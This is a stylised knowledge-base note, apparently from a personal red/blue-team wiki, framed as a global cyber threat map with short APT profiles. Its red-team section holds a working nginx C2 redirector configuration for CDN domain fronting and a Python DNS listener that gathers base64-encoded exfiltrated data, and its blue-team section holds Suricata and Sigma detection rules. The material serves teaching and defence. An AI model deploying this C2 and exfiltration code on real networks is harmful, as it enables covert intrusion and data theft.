---
title: "Global Cyber Threat Map & Satellite Telemetry Deck"
aliases:
  - "Threat Map"
  - "Global Cyber Map"
  - "Satellite Telemetry"
  - "Global C2 Uplink"
tags:
  - hub/threat-map
  - threat-intel/apt
  - offensive-security/c2-routing
  - blue-team/threat-hunting
  - ui/global-matrix
color: "#00f0ff"
icon: "🌍"
flame: "burning-cyan-inferno"
date_created: 2026-09-27
last_modified: 2026-09-27
status: Master Operational Cyber Map v6.0
classification: RESTRICTED // GLOBAL_OPERATIONS_LEVEL_5
summary: "Interactive global cyber warfare threat map and satellite telemetry console featuring animated orbital satellite relays, multi-region C2 node beacons, APT actor dossiers, and dual-lens global infrastructure runbooks."
---

<!-- BREADCRUMB TELEMETRY -->
<div style="font-family: var(--font-monospace); font-size: 11px; color: #4d6980; margin-bottom: 14px; letter-spacing: 0.5px; display: flex; justify-content: space-between; align-items: center; border-bottom: 1px solid rgba(0, 245, 255, 0.15); padding-bottom: 6px;">
  <div>[[Cyber Command Deck|Cyber Command Deck]] / <span style="color: #00f0ff; font-weight: bold;">Global Cyber Threat Map</span></div>
  <div style="display: flex; gap: 10px; font-size: 10px;">
    <span style="color: #00f0ff; font-weight: 700;">● SAT-UPLINK: SYNCHRONIZED</span>
    <span style="color: #ff0055; font-weight: 700;">● 3 ACTIVE APT THREATS</span>
    <span style="color: #00ff66; font-weight: 700;">● 4 C2 RELAY BEACONS</span>
  </div>
</div>

<!-- MISSION HUD HEADER -->
<div class="mission-header" style="border-top: 3px solid #00f0ff; background: linear-gradient(180deg, rgba(0, 240, 255, 0.08) 0%, rgba(7, 11, 18, 0.95) 100%);">
  <div class="mission-top-strip">
    <span class="mission-id" style="color: #00f0ff;">[GEOSPATIAL_CONSOLE // GLOBAL_WARFARE_SUITE v6.0]</span>
    <span class="mission-clearance" style="color: #ff0055; border-color: rgba(255, 0, 85, 0.4);">CLEARANCE: RED_TEAM_LEAD // CYBER_INTEL</span>
  </div>
  <h1 class="mission-title">GLOBAL <span class="accent-cyan">THREAT MAP</span> &amp; <span class="accent-crimson" style="color: #ff0055;">SATELLITE UPLINK</span></h1>
  <div style="color: #8faec5; font-size: 13px; line-height: 1.6;">
    Geospatial command-and-control visualization tracking global adversary infrastructure, high-altitude satellite relays, cross-border data exfiltration corridors, and nation-state advanced persistent threat (APT) actor movements.
  </div>
  <div class="mission-metrics-row" style="margin-top: 14px;">
    <div class="mission-metric">ORBITAL UPLINK: <strong style="color: #00f0ff;">GHOST-SAT-04 (GEO 35,786 KM)</strong></div>
    <div class="mission-metric">C2 INFRASTRUCTURE: <strong style="color: #00ff66;">MULTI-REGION FAST-FLUX</strong></div>
    <div class="mission-metric">EXFIL CORRIDOR: <strong style="color: #ff0055;">ACTIVE OVER HTTPS / DNS</strong></div>
  </div>
</div>

<!-- GLOBAL MAP & COCKPIT CONTAINER -->
<div class="glass-box" style="padding: 22px; margin: 20px 0; background: rgba(10, 16, 28, 0.92); border: 1px solid rgba(0, 240, 255, 0.35); border-radius: 12px; box-shadow: 0 16px 50px rgba(0,0,0,0.8);">
  <!-- SVG VECTOR GLOBAL MAP WITH ORBITAL SATELLITE -->
  <svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 900 440" width="100%" height="auto" style="display: block; margin: 0 auto; filter: drop-shadow(0 0 20px rgba(0, 240, 255, 0.2));">
    <defs>
      <radialGradient id="space-bg" cx="50%" cy="50%" r="50%">
        <stop offset="0%" stop-color="#0a1c33" stop-opacity="0.95" />
        <stop offset="60%" stop-color="#050e1c" stop-opacity="0.98" />
        <stop offset="100%" stop-color="#02050b" stop-opacity="1" />
      </radialGradient>
      <linearGradient id="orbital-beam" x1="0%" y1="0%" x2="100%" y2="100%">
        <stop offset="0%" stop-color="#00f0ff" stop-opacity="0.7" />
        <stop offset="100%" stop-color="#00f0ff" stop-opacity="0.05" />
      </linearGradient>
      <linearGradient id="exfil-stream" x1="0%" y1="0%" x2="100%" y2="0%">
        <stop offset="0%" stop-color="#ff0055" stop-opacity="0.2" />
        <stop offset="50%" stop-color="#ff0055" stop-opacity="0.8" />
        <stop offset="100%" stop-color="#00ff66" stop-opacity="0.2" />
      </linearGradient>
    </defs>
    <style>
      @keyframes orbit-drift {
        0% { transform: rotate(0deg); }
        100% { transform: rotate(360deg); }
      }
      @keyframes beacon-ping {
        0% { r: 4px; opacity: 1; stroke-width: 2px; }
        70% { r: 20px; opacity: 0.3; stroke-width: 1px; }
        100% { r: 28px; opacity: 0; }
      }
      @keyframes satellite-pass {
        0% { transform: translate(120px, 60px); }
        50% { transform: translate(450px, 90px); }
        100% { transform: translate(780px, 140px); }
      }
      @keyframes dash-flow {
        0% { stroke-dashoffset: 40; }
        100% { stroke-dashoffset: 0; }
      }
      .anim-orbit {
        animation: satellite-pass 16s ease-in-out infinite alternate;
      }
      .anim-ping-node {
        animation: beacon-ping 2s cubic-bezier(0.1, 0.8, 0.2, 1) infinite;
      }
      .flight-stream-line {
        stroke-dasharray: 6, 6;
        animation: dash-flow 1.5s linear infinite;
      }
      .map-node-label {
        font-family: var(--font-monospace, monospace);
        font-size: 8.5px;
        font-weight: 700;
        dominant-baseline: middle;
      }
      .grid-line-txt {
        font-family: var(--font-monospace, monospace);
        font-size: 7.5px;
        fill: rgba(0, 240, 255, 0.35);
      }
    </style>
    <!-- Background Canvas -->
    <rect width="900" height="440" rx="8" fill="url(#space-bg)" stroke="rgba(0, 240, 255, 0.3)" stroke-width="1.5" />
    <!-- Geospatial Coordinate Grid Lines -->
    <line x1="40" y1="110" x2="860" y2="110" stroke="rgba(0, 240, 255, 0.12)" stroke-width="1" />
    <line x1="40" y1="220" x2="860" y2="220" stroke="rgba(0, 240, 255, 0.2)" stroke-width="1.5" />
    <line x1="40" y1="330" x2="860" y2="330" stroke="rgba(0, 240, 255, 0.12)" stroke-width="1" />
    <line x1="225" y1="30" x2="225" y2="410" stroke="rgba(0, 240, 255, 0.12)" stroke-width="1" />
    <line x1="450" y1="30" x2="450" y2="410" stroke="rgba(0, 240, 255, 0.2)" stroke-width="1.5" />
    <line x1="675" y1="30" x2="675" y2="410" stroke="rgba(0, 240, 255, 0.12)" stroke-width="1" />
    <!-- Latitude / Longitude Labels -->
    <text class="grid-line-txt" x="48" y="105">LAT +45°00'N</text>
    <text class="grid-line-txt" x="48" y="215">EQUATOR 00°00'</text>
    <text class="grid-line-txt" x="48" y="325">LAT -45°00'S</text>
    <text class="grid-line-txt" x="230" y="42">LON -90°W</text>
    <text class="grid-line-txt" x="455" y="42">PRIME MERIDIAN 00°</text>
    <text class="grid-line-txt" x="680" y="42">LON +90°E</text>
    <!-- Vector Continents Landmass Shapes -->
    <!-- North America -->
    <path d="M 120 70 L 220 75 L 260 120 L 240 160 L 210 180 L 195 240 L 175 220 L 140 180 L 110 140 L 95 90 Z" fill="rgba(0, 240, 255, 0.08)" stroke="rgba(0, 240, 255, 0.45)" stroke-width="1.2" />
    <!-- South America -->
    <path d="M 210 245 L 270 260 L 290 310 L 255 390 L 220 370 L 200 300 Z" fill="rgba(0, 240, 255, 0.08)" stroke="rgba(0, 240, 255, 0.45)" stroke-width="1.2" />
    <!-- Europe -->
    <path d="M 430 75 L 500 70 L 530 110 L 490 140 L 440 145 L 420 110 Z" fill="rgba(0, 240, 255, 0.08)" stroke="rgba(0, 240, 255, 0.45)" stroke-width="1.2" />
    <!-- Africa -->
    <path d="M 430 160 L 510 165 L 540 240 L 490 340 L 440 310 L 415 220 Z" fill="rgba(0, 240, 255, 0.08)" stroke="rgba(0, 240, 255, 0.45)" stroke-width="1.2" />
    <!-- Asia -->
    <path d="M 525 70 L 730 65 L 770 120 L 740 190 L 680 230 L 610 210 L 540 160 Z" fill="rgba(0, 240, 255, 0.08)" stroke="rgba(0, 240, 255, 0.45)" stroke-width="1.2" />
    <!-- Australia -->
    <path d="M 690 280 L 780 270 L 800 330 L 730 350 L 680 320 Z" fill="rgba(0, 240, 255, 0.08)" stroke="rgba(0, 240, 255, 0.45)" stroke-width="1.2" />
    <!-- C2 Data Exfiltration Flight Lines (Curved Streams) -->
    <!-- Washington DC to Frankfurt -->
    <path class="flight-stream-line" d="M 220 135 Q 340 70 470 115" stroke="#00f0ff" stroke-width="1.5" fill="none" opacity="0.8" />
    <!-- Frankfurt to Moscow (Adversary Track) -->
    <path class="flight-stream-line" d="M 470 115 Q 520 90 560 100" stroke="#ff0055" stroke-width="1.8" fill="none" opacity="0.9" />
    <!-- Frankfurt to Tokyo -->
    <path class="flight-stream-line" d="M 470 115 Q 610 80 745 135" stroke="#00ff66" stroke-width="1.5" fill="none" opacity="0.8" />
    <!-- Live Tactical Threat Beacons -->
    <!-- NODE 01: US-EAST C2 (Ashburn, VA) -->
    <g transform="translate(220, 135)">
      <circle class="anim-ping-node" cx="0" cy="0" r="4" stroke="#00f0ff" fill="none" />
      <circle cx="0" cy="0" r="4.5" fill="#00f0ff" />
      <rect x="10" y="-10" width="105" height="20" rx="3" fill="#070b12" stroke="#00f0ff" stroke-width="1" opacity="0.95" />
      <text class="map-node-label" x="14" y="2" fill="#00f0ff">US-EAST [C2 RELAY]</text>
    </g>
    <!-- NODE 02: EU-CENTRAL (Frankfurt) -->
    <g transform="translate(470, 115)">
      <circle class="anim-ping-node" cx="0" cy="0" r="4" stroke="#00ff66" fill="none" style="animation-delay: 0.6s;" />
      <circle cx="0" cy="0" r="4.5" fill="#00ff66" />
      <rect x="10" y="-10" width="105" height="20" rx="3" fill="#070b12" stroke="#00ff66" stroke-width="1" opacity="0.95" />
      <text class="map-node-label" x="14" y="2" fill="#00ff66">EU-CENTRAL [PIVOT]</text>
    </g>
    <!-- NODE 03: AP-EAST (Tokyo) -->
    <g transform="translate(745, 135)">
      <circle class="anim-ping-node" cx="0" cy="0" r="4" stroke="#ffb800" fill="none" style="animation-delay: 1.1s;" />
      <circle cx="0" cy="0" r="4.5" fill="#ffb800" />
      <rect x="10" y="-10" width="112" height="20" rx="3" fill="#070b12" stroke="#ffb800" stroke-width="1" opacity="0.95" />
      <text class="map-node-label" x="14" y="2" fill="#ffb800">AP-EAST [DNS INGRESS]</text>
    </g>
    <!-- NODE 04: APT THREAT CLUSTER (Hostile Exfil) -->
    <g transform="translate(560, 100)">
      <circle class="anim-ping-node" cx="0" cy="0" r="4" stroke="#ff0055" fill="none" style="animation-delay: 0.3s;" />
      <circle cx="0" cy="0" r="5" fill="#ff0055" />
      <rect x="-8" y="-8" width="16" height="16" fill="none" stroke="#ff0055" stroke-width="1.2" />
      <rect x="12" y="-10" width="118" height="20" rx="3" fill="#070b12" stroke="#ff0055" stroke-width="1" opacity="0.95" />
      <text class="map-node-label" x="16" y="2" fill="#ff0055">APT29 [EXFIL TARGET]</text>
    </g>
    <!-- SATELLITE ORBIT PATH & SATELLITE CRAFT -->
    <ellipse cx="450" cy="100" rx="360" ry="60" fill="none" stroke="rgba(0, 240, 255, 0.2)" stroke-width="1" stroke-dasharray="3, 5" />
    <g class="anim-orbit">
      <!-- Satellite Craft Geometry -->
      <polygon points="0,-6 6,0 0,6 -6,0" fill="#00f0ff" stroke="#ffffff" stroke-width="1" />
      <line x1="-14" y1="0" x2="-6" y2="0" stroke="#00f0ff" stroke-width="2" />
      <line x1="6" y1="0" x2="14" y2="0" stroke="#00f0ff" stroke-width="2" />
      <!-- Telemetry Downlink Beam -->
      <polygon points="0,0 -40,120 40,120" fill="url(#orbital-beam)" opacity="0.35" />
      <rect x="16" y="-8" width="128" height="18" rx="2" fill="#070b12" stroke="#00f0ff" stroke-width="0.8" opacity="0.9" />
      <text class="map-node-label" x="20" y="3" fill="#00f0ff">GHOST-SAT-04 [TELEMETRY]</text>
    </g>
  </svg>

  <!-- GEOSPATIAL TELEMETRY STATUS ROW -->
  <div style="display: grid; grid-template-columns: repeat(4, 1fr); gap: 12px; margin-top: 16px; font-family: var(--font-monospace);">
    <div style="background: rgba(7, 11, 18, 0.85); border: 1px solid rgba(0, 240, 255, 0.25); border-radius: 6px; padding: 10px 14px;">
      <div style="font-size: 10px; color: #627d98;">SATELLITE SUB-POINT</div>
      <div style="font-size: 13px; color: #00f0ff; font-weight: bold; margin-top: 2px;">51.16° N, 10.45° E</div>
    </div>
    <div style="background: rgba(7, 11, 18, 0.85); border: 1px solid rgba(0, 255, 102, 0.25); border-radius: 6px; padding: 10px 14px;">
      <div style="font-size: 10px; color: #627d98;">UPLINK CARRIER (X-BAND)</div>
      <div style="font-size: 13px; color: #00ff66; font-weight: bold; margin-top: 2px;">8.420 GHz [LOCK]</div>
    </div>
    <div style="background: rgba(7, 11, 18, 0.85); border: 1px solid rgba(255, 184, 0, 0.25); border-radius: 6px; padding: 10px 14px;">
      <div style="font-size: 10px; color: #627d98;">EXFIL DATA THROUGHPUT</div>
      <div style="font-size: 13px; color: #ffb800; font-weight: bold; margin-top: 2px;">14.8 MB/s (AES-256)</div>
    </div>
    <div style="background: rgba(7, 11, 18, 0.85); border: 1px solid rgba(255, 0, 85, 0.25); border-radius: 6px; padding: 10px 14px;">
      <div style="font-size: 10px; color: #627d98;">INTERCEPT ALERTS</div>
      <div style="font-size: 13px; color: #ff0055; font-weight: bold; margin-top: 2px;">2 ACTIVE HUBS</div>
    </div>
  </div>
</div>

---

### 🥷 Nation-State Adversary Dossiers & Active Campaigns

<div style="display: grid; grid-template-columns: repeat(auto-fit, minmax(280px, 1fr)); gap: 14px; margin: 18px 0; font-family: var(--font-monospace);">
  <!-- APT29 -->
  <div style="background: rgba(255, 0, 85, 0.08); border: 1px solid rgba(255, 0, 85, 0.4); border-left: 3px solid #ff0055; border-radius: 6px; padding: 14px 16px;">
    <div style="display: flex; justify-content: space-between; align-items: center; margin-bottom: 6px;">
      <span style="color: #ff0055; font-size: 11px; font-weight: 800;">🔴 THREAT PROFILE // APT29 (COZY BEAR)</span>
      <span style="font-size: 9px; background: rgba(255,0,85,0.2); color: #ff0055; border: 1px solid #ff0055; padding: 1px 6px; border-radius: 2px;">TIER 1 APT</span>
    </div>
    <div style="font-size: 12px; color: #e0f7f6; font-weight: 700; margin-bottom: 4px;">OPERATIONAL FOCUS: DIPLOMATIC &amp; CLOUD IAM</div>
    <div style="font-size: 10px; color: #8faec5; line-height: 1.5;">
      Specializes in Golden SAML token forgery, Microsoft 365 Graph API exfiltration, and stealthy living-off-the-land PowerShell stagers. Uses dormant CloudFront domain fronting for C2 ingress.
    </div>
  </div>
  <!-- FIN7 -->
  <div style="background: rgba(255, 184, 0, 0.08); border: 1px solid rgba(255, 184, 0, 0.4); border-left: 3px solid #ffb800; border-radius: 6px; padding: 14px 16px;">
    <div style="display: flex; justify-content: space-between; align-items: center; margin-bottom: 6px;">
      <span style="color: #ffb800; font-size: 11px; font-weight: 800;">🟡 THREAT PROFILE // FIN7 (CARBANAK GROUP)</span>
      <span style="font-size: 9px; background: rgba(255,184,0,0.2); color: #ffb800; border: 1px solid #ffb800; padding: 1px 6px; border-radius: 2px;">CYBERCRIME SYNDICATE</span>
    </div>
    <div style="font-size: 12px; color: #e0f7f6; font-weight: 700; margin-bottom: 4px;">OPERATIONAL FOCUS: FINANCIAL INFILTRATION</div>
    <div style="font-size: 10px; color: #8faec5; line-height: 1.5;">
      Weaponizes weaponized Word/LNK attachments, in-memory CARBANAK backdoors, and Point-of-Sale memory scrapers. Utilizes DNS TXT tunneling for zero-network payload staging.
    </div>
  </div>
  <!-- LAZARUS -->
  <div style="background: rgba(176, 38, 255, 0.08); border: 1px solid rgba(176, 38, 255, 0.4); border-left: 3px solid #b026ff; border-radius: 6px; padding: 14px 16px;">
    <div style="display: flex; justify-content: space-between; align-items: center; margin-bottom: 6px;">
      <span style="color: #b026ff; font-size: 11px; font-weight: 800;">🟣 THREAT PROFILE // LAZARUS (HIDDEN COBRA)</span>
      <span style="font-size: 9px; background: rgba(176,38,255,0.2); color: #b026ff; border: 1px solid #b026ff; padding: 1px 6px; border-radius: 2px;">NATION-STATE</span>
    </div>
    <div style="font-size: 12px; color: #e0f7f6; font-weight: 700; margin-bottom: 4px;">OPERATIONAL FOCUS: CRYPTO THEFT &amp; DEFENSE CONTRACTS</div>
    <div style="font-size: 10px; color: #8faec5; line-height: 1.5;">
      Deploys trojanized npm packages, cross-platform AppleJEUS backdoors, and custom XOR-encrypted socket loaders. Targets defense contractors through LinkedIn weaponized job lure PDFs.
    </div>
  </div>
</div>

---

# 🔴 SECTION 01 // RED TEAM GLOBAL C2 INFRASTRUCTURE

### High-Resiliency Fast-Flux & CDN Domain Fronting Tradecraft

Enterprise egress firewalls inspect outbound IP reputation and SNI headers. Advanced red team operators construct distributed global command-and-control redirectors utilizing major Content Delivery Networks (CDNs like CloudFront, Cloudflare, Fastly).

```
+───────────────────────────+    HTTPS Request (Host: evil.com)     +────────────────────────────+
| Victim Compromised Host   | ────────────────────────────────────> | CloudFront Edge Node       |
| (SNI: cdn.legit-site.com) |                                       | (Accepts TLS Handshake)    |
+───────────────────────────+                                       +────────────────────────────+
                                                                                  │
                                                                                  │ Forwarded to Origin
                                                                                  v
                                                                    +────────────────────────────+
                                                                    | Hidden Teamserver Listener |
                                                                    | (10.10.14.88:443)          |
                                                                    +────────────────────────────+
```

> [!code-red] OPERATOR_INFRASTRUCTURE // NGINX REVERSE C2 REDIRECTOR CONFIGURATION
> ```nginx
> # Secure redirector terminating fronted CDN connections and forwarding to Teamserver
> server {
>     listen 443 ssl http2;
>     server_name legit-cdn-endpoint.azureedge.net;
> 
>     ssl_certificate /etc/letsencrypt/live/c2.ghostnet.live/fullchain.pem;
>     ssl_certificate_key /etc/letsencrypt/live/c2.ghostnet.live/privkey.pem;
> 
>     # Drop scanners and unauthenticated requests to legitimate corporate decoy
>     location / {
>         if ($http_user_agent !~* "(GhostAgent/6.0|Mozilla/5.0.*Gecko)") {
>             return 302 https://www.microsoft.com;
>         }
>         proxy_pass https://10.10.14.88:8443;
>         proxy_set_header Host $host;
>         proxy_set_header X-Forwarded-For $remote_addr;
>         proxy_ssl_verify off;
>     }
> }
> ```

---

### Covert DNS Tunneling & Base64 TXT Record Exfiltration

When targets operate inside heavily isolated enclaves with no direct web access, DNS queries dispatched to internal resolvers will recursively resolve against authoritative name servers controlled by the red team.

> [!code-red] OPERATOR_EXFIL // PYTHON DNS TXT DATA HARVESTER
> ```python
> import dnslib, socket, base64
> 
> # Listen on port 53 as Authoritative Name Server for ghostnet.live
> sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
> sock.bind(('0.0.0.0', 53))
> print("[*] Authoritative DNS Exfil Server Active on Port 53...")
> 
> while True:
>     data, addr = sock.recvfrom(1024)
>     request = dnslib.DNSRecord.parse(data)
>     qname = str(request.q.qname)
>     # Extract exfiltrated chunk prepended to domain: <base64_chunk>.exfil.ghostnet.live
>     chunk = qname.split('.exfil.ghostnet.live')[0]
>     print(f"[+] Ingested Data Chunk ({len(chunk)} bytes): {chunk}")
> ```

---

# 🔵 SECTION 02 // BLUE & PURPLE TEAM DEFENSE

### JA3/JA4 TLS Fingerprinting & CDN Domain Fronting Detection

Because domain fronting relies on a mismatch between the **TLS Client Hello Server Name Indication (SNI)** and the decrypted **HTTP `Host` Header**, network defense sensors evaluate session integrity at the perimeter proxy.

> [!code-blue] SOC_TELEMETRY // SURICATA DOMAIN FRONTING ALERT RULE
> ```yaml
> alert http any any -> any any (
>     msg:"GHOST_NET_DEFENSE: Potential Domain Fronting Discrepancy Detected";
>     flow:established,to_server;
>     content:"Host|3a 20|";
>     http_header;
>     pcre:"/Host:\s+(?!([^\r\n]+\.)?legit-cdn\.com)[^\r\n]+/i";
>     classtype:bad-unknown;
>     sid:9002001;
>     rev:1;
> )
> ```

---

### Production Sigma Rule: Suspicious High-Volume DNS TXT Queries (DNS Tunneling)

> [!code-blue] SIGMA_RULE // ANOMALOUS DNS TXT EXFILTRATION VOLUME
> ```yaml
> title: High-Frequency Large DNS TXT Queries Characteristic of C2 Exfiltration
> id: 4f18b392-1982-4c28-9fa1-018274f82a19
> status: production
> description: Detects processes issuing rapid, high-entropy DNS TXT queries indicating data exfiltration or tunneling
> references:
>     - https://attack.mitre.org/techniques/T1071/004/
> author: GHOST_NET Cyber Defense Core
> date: 2026-09-27
> logsource:
>     category: dns_query
>     product: windows
> detection:
>     selection:
>         QueryType: 'TXT'
>         QueryName|contains: '.live'
>     filter_known_cloud:
>         QueryName|endswith:
>             - 'google.com'
>             - 'microsoft.com'
>     condition: selection and not filter_known_cloud
> fields:
>     - Image
>     - QueryName
>     - QueryResults
> level: high
> ```

---

## 🔗 Neural Synapse Connections
* **Mission Control:** [[Cyber Command Deck|Cyber Command Deck]]
* **Tactical Airspace Radar:** [[Tactical Cyber Radar & Electronic Warfare Console|Radar Console]]
* **Kill Chain Tracker:** [[Red Team Operations Board|Operations Board]]
* **Payload Engineering:** [[File Transfer|File Transfer & LOTL Delivery]]
* **Local Elevation:** [[Privilege Escalation|Privilege Escalation (UID 0)]]
